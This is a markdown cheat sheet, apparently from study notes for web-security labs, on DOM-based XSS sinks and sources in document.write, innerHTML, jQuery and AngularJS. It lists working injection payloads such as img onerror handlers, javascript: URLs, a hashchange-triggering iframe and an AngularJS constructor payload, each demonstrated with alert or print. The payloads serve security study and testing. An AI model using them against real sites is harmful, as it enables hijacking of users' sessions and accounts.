# DOM XSS: sinks, sources, frameworks, reflected/stored

## document.write sink
Accepts `<script>`: `document.write('... <script>alert(document.domain)</script> ...')`. Watch the
surrounding context - you may need to close an element first (e.g. the lab where the sink is inside a
`<select>`: close `</option></select>` before the script).

## innerHTML sink
Modern browsers do NOT run `<script>` or `svg onload` via innerHTML. Use an element that fires an event:
`element.innerHTML = '... <img src=1 onerror=alert(document.domain)> ...'` (or `<iframe>`).

## jQuery sinks
- `attr("href", returnUrl)` from `location.search`: `?returnUrl=javascript:alert(document.domain)` -
  executes when the (back)link is clicked.
- `$()` selector + `location.hash` (hashchange handler, older jQuery): `$(location.hash)` injects HTML.
  jQuery >=1.9 blocks a leading `#`, but the `$()` sink is still exploitable with full control from a
  non-`#` source. Trigger hashchange without user action:
  `<iframe src="https://vuln#" onload="this.src+='<img src=1 onerror=alert(1)>'">`.
- Also: `.html()`, `.append()`, `.before()`, `$.parseHTML()`, etc. (see sources-and-sinks).

## AngularJS
With `ng-app` on an element, AngularJS evaluates `{{ }}` expressions - JS without angle brackets/events:
`{{constructor.constructor('alert(document.domain)')()}}` (works even when `<>` and `"` are HTML-encoded).
See `redirect-cookie-and-chains.md` for Vue and the full CSTI payload set.

## Reflected and stored DOM XSS
- Reflected DOM XSS: the server echoes a request param into the response (e.g. into a JS string), and a
  client script then feeds it to a sink: `eval('var data = "<reflected>"')` -> break out of the string.
- Stored DOM XSS: server stores data (a comment author), later a script does `element.innerHTML =
  comment.author`.
These are DOM sinks fed by server-provided (but attacker-origin) data - test the client script, not just
the server reflection.

## Testing notes
- Chrome/Firefox/Safari URL-encode `location.search` and `location.hash`; a payload needing raw `<`/`"`
  may fail there - try the fragment, another source, or a context that tolerates encoding.
- Identify the context of your marker (HTML text / attribute / JS string) and craft the breakout for it.
- Confirm with `alert(document.domain)` (or `print()` when a WAF blocks `alert`).
